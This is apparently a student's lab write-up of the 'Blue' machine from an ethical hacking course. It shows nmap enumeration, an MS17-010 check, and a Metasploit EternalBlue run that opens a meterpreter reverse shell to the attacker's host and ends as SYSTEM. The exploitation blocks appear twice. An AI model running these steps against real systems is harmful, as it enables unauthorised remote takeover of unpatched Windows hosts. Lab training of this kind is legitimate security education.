# Blue

This machine was a part of TCM Practical Ethical Hacking capstone.

## Enumeration

### NMAP
The nmap scan shows several peices of import information. The open ports 135 and 445 tell us that smb is running and the machine is Windows 7.  
```
$ sudo nmap -T4 -sV -sC -O -p- 172.16.16.135
Starting Nmap 7.92 ( https://nmap.org ) at 2022-08-29 17:34 EDT
Nmap scan report for 172.16.16.135
Host is up (0.00089s latency).
Not shown: 65526 closed tcp ports (reset)
PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows 7 Ultimate 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
49157/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 00:0C:29:E7:2C:B4 (VMware)
Device type: general purpose
Running: Microsoft Windows 7|2008|8.1
OS CPE: cpe:/o:microsoft:windows_7::- cpe:/o:microsoft:windows_7::sp1 cpe:/o:microsoft:windows_server_2008::sp1 cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_8 cpe:/o:microsoft:windows_8.1
OS details: Microsoft Windows 7 SP0 - SP1, Windows Server 2008 SP1, Windows Server 2008 R2, Windows 8, or Windows 8.1 Update 1
Network Distance: 1 hop
Service Info: Host: WIN-845Q99OO4PP; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery: 
|   OS: Windows 7 Ultimate 7601 Service Pack 1 (Windows 7 Ultimate 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1
|   Computer name: WIN-845Q99OO4PP
|   NetBIOS computer name: WIN-845Q99OO4PP\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2022-08-29T17:36:13-04:00
|_clock-skew: mean: 1h19m59s, deviation: 2h18m33s, median: 0s
|_nbstat: NetBIOS name: WIN-845Q99OO4PP, NetBIOS user: <unknown>, NetBIOS MAC: 00:0c:29:e7:2c:b4 (VMware)
| smb2-time: 
|   date: 2022-08-29T21:36:13
|_  start_date: 2022-08-29T21:28:00
| smb2-security-mode: 
|   2.1: 
|_    Message signing enabled but not required
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 92.03 seconds
```

Since the machine is Windows 7 and SMB is running my first thought goes straight to EternalBlue. Let's check to see if the host is vulnerable. 
```
$ sudo nmap -p445 --script smb-vuln-ms17-010 172.16.16.135
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-04 15:45 EDT
Nmap scan report for 172.16.16.135
Host is up (0.00053s latency).

PORT    STATE SERVICE
445/tcp open  microsoft-ds
MAC Address: 00:0C:29:E7:2C:B4 (VMware)

Host script results:
| smb-vuln-ms17-010: 
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|           
|     Disclosure date: 2017-03-14
|     References:
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
|_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/

Nmap done: 1 IP address (1 host up) scanned in 5.13 seconds
```

This ms17-010 nmap script confirms that the host is indeed vulnerable to EternalBlue. 

## Exploitation

### Metasploit

Let's start by searching for Eternalblue exploits. In the below output number 0 looks to be the most promising so let's try it.
```
msf6 > search ms17-010

Matching Modules
================

   #  Name                                      Disclosure Date  Rank     Check  Description
   -  ----                                      ---------------  ----     -----  -----------
   0  exploit/windows/smb/ms17_010_eternalblue  2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1  exploit/windows/smb/ms17_010_psexec       2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   2  auxiliary/admin/smb/ms17_010_command      2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   3  auxiliary/scanner/smb/smb_ms17_010                         normal   No     MS17-010 SMB RCE Detection
   4  exploit/windows/smb/smb_doublepulsar_rce  2017-04-14       great    Yes    SMB DOUBLEPULSAR Remote Code Execution


Interact with a module by name or index. For example info 4, use 4 or use exploit/windows/smb/smb_doublepulsar_rce
```

Type: `use 0`

Now we need to set our target host as follows

```
msf6 exploit(windows/smb/ms17_010_eternalblue) > options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS                          yes       The target host(s), see https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploit
   RPORT          445              yes       The target port (TCP)
   SMBDomain                       no        (Optional) The Windows domain to use for authentication. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.


Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     172.16.16.132    yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic Target


msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 172.16.16.135
```

Now we are ready to run our exploit
```
msf6 exploit(windows/smb/ms17_010_eternalblue) > run

[*] Started reverse TCP handler on 172.16.16.132:4444 
[*] 172.16.16.135:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 172.16.16.135:445     - Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[*] 172.16.16.135:445     - Scanned 1 of 1 hosts (100% complete)
[+] 172.16.16.135:445 - The target is vulnerable.
[*] 172.16.16.135:445 - Connecting to target for exploitation.
[+] 172.16.16.135:445 - Connection established for exploitation.
[+] 172.16.16.135:445 - Target OS selected valid for OS indicated by SMB reply
[*] 172.16.16.135:445 - CORE raw buffer dump (38 bytes)
[*] 172.16.16.135:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 55 6c 74 69 6d 61  Windows 7 Ultima
[*] 172.16.16.135:445 - 0x00000010  74 65 20 37 36 30 31 20 53 65 72 76 69 63 65 20  te 7601 Service 
[*] 172.16.16.135:445 - 0x00000020  50 61 63 6b 20 31                                Pack 1          
[+] 172.16.16.135:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 172.16.16.135:445 - Trying exploit with 12 Groom Allocations.
[*] 172.16.16.135:445 - Sending all but last fragment of exploit packet
[*] 172.16.16.135:445 - Starting non-paged pool grooming
[+] 172.16.16.135:445 - Sending SMBv2 buffers
[+] 172.16.16.135:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 172.16.16.135:445 - Sending final SMBv2 buffers.
[*] 172.16.16.135:445 - Sending last fragment of exploit packet!
[*] 172.16.16.135:445 - Receiving response from exploit packet
[+] 172.16.16.135:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 172.16.16.135:445 - Sending egg to corrupted connection.
[*] 172.16.16.135:445 - Triggering free of corrupted buffer.
[*] Sending stage (200774 bytes) to 172.16.16.135
[*] Meterpreter session 1 opened (172.16.16.132:4444 -> 172.16.16.135:49160) at 2022-09-04 16:21:39 -0400
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=

meterpreter > shell
Process 572 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>
```

Searching for EternalBlue there are two options
```
$ searchsploit ms17-010                                    
------------------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                                |  Path
------------------------------------------------------------------------------ ---------------------------------
Microsoft Windows - 'EternalRomance'/'EternalSynergy'/'EternalChampion' SMB R | windows/remote/43970.rb
Microsoft Windows - SMB Remote Code Execution Scanner (MS17-010) (Metasploit) | windows/dos/41891.rb
Microsoft Windows 7/2008 R2 - 'EternalBlue' SMB Remote Code Execution (MS17-0 | windows/remote/42031.py
Microsoft Windows 7/8.1/2008 R2/2012 R2/2016 R2 - 'EternalBlue' SMB Remote Co | windows/remote/42315.py
Microsoft Windows 8/8.1/2012 R2 (x64) - 'EternalBlue' SMB Remote Code Executi | windows_x86-64/remote/42030.py
Microsoft Windows Server 2008 R2 (x64) - 'SrvOs2FeaToNt' SMB Remote Code Exec | windows_x86-64/remote/41987.py
------------------------------------------------------------------------------ ---------------------------------
Shellcodes: No Results

```
I was unable to get the two python exploits to work
windows/remote/42031.py
windows/remote/42315.py

Using Metasploit
```
msf6 > search ms17-010

Matching Modules
================

   #  Name                                      Disclosure Date  Rank     Check  Description
   -  ----                                      ---------------  ----     -----  -----------
   0  exploit/windows/smb/ms17_010_eternalblue  2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1  exploit/windows/smb/ms17_010_psexec       2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   2  auxiliary/admin/smb/ms17_010_command      2017-03-14       normal   No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution
   3  auxiliary/scanner/smb/smb_ms17_010                         normal   No     MS17-010 SMB RCE Detection
   4  exploit/windows/smb/smb_doublepulsar_rce  2017-04-14       great    Yes    SMB DOUBLEPULSAR Remote Code Execution


Interact with a module by name or index. For example info 4, use 4 or use exploit/windows/smb/smb_doublepulsar_rce

```

Type: `use 0`

Now we need to set our target host as follows

```
msf6 exploit(windows/smb/ms17_010_eternalblue) > options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS                          yes       The target host(s), see https://github.com/rapid7/metasploit-framework/wiki/Using-Metasploit
   RPORT          445              yes       The target port (TCP)
   SMBDomain                       no        (Optional) The Windows domain to use for authentication. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embedded Standard 7 target machines.


Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     172.16.16.132    yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic Target


msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 172.16.16.135
```

Now we are ready to run our exploit
```
msf6 exploit(windows/smb/ms17_010_eternalblue) > run

[*] Started reverse TCP handler on 172.16.16.132:4444 
[*] 172.16.16.135:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 172.16.16.135:445     - Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[*] 172.16.16.135:445     - Scanned 1 of 1 hosts (100% complete)
[+] 172.16.16.135:445 - The target is vulnerable.
[*] 172.16.16.135:445 - Connecting to target for exploitation.
[+] 172.16.16.135:445 - Connection established for exploitation.
[+] 172.16.16.135:445 - Target OS selected valid for OS indicated by SMB reply
[*] 172.16.16.135:445 - CORE raw buffer dump (38 bytes)
[*] 172.16.16.135:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 55 6c 74 69 6d 61  Windows 7 Ultima
[*] 172.16.16.135:445 - 0x00000010  74 65 20 37 36 30 31 20 53 65 72 76 69 63 65 20  te 7601 Service 
[*] 172.16.16.135:445 - 0x00000020  50 61 63 6b 20 31                                Pack 1          
[+] 172.16.16.135:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 172.16.16.135:445 - Trying exploit with 12 Groom Allocations.
[*] 172.16.16.135:445 - Sending all but last fragment of exploit packet
[*] 172.16.16.135:445 - Starting non-paged pool grooming
[+] 172.16.16.135:445 - Sending SMBv2 buffers
[+] 172.16.16.135:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 172.16.16.135:445 - Sending final SMBv2 buffers.
[*] 172.16.16.135:445 - Sending last fragment of exploit packet!
[*] 172.16.16.135:445 - Receiving response from exploit packet
[+] 172.16.16.135:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 172.16.16.135:445 - Sending egg to corrupted connection.
[*] 172.16.16.135:445 - Triggering free of corrupted buffer.
[*] Sending stage (200774 bytes) to 172.16.16.135
[*] Meterpreter session 1 opened (172.16.16.132:4444 -> 172.16.16.135:49160) at 2022-09-04 16:21:39 -0400
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 172.16.16.135:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=

meterpreter > shell
Process 572 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>
```

In the above commands you can see where the exploit worked successfully and I was prompted with a meterpreter session. We can get a system command shell by running the command `shell`. Then I executed the `whoami` command resulting in `nt authority/system` which is the most powerful account on a Windows machine. 
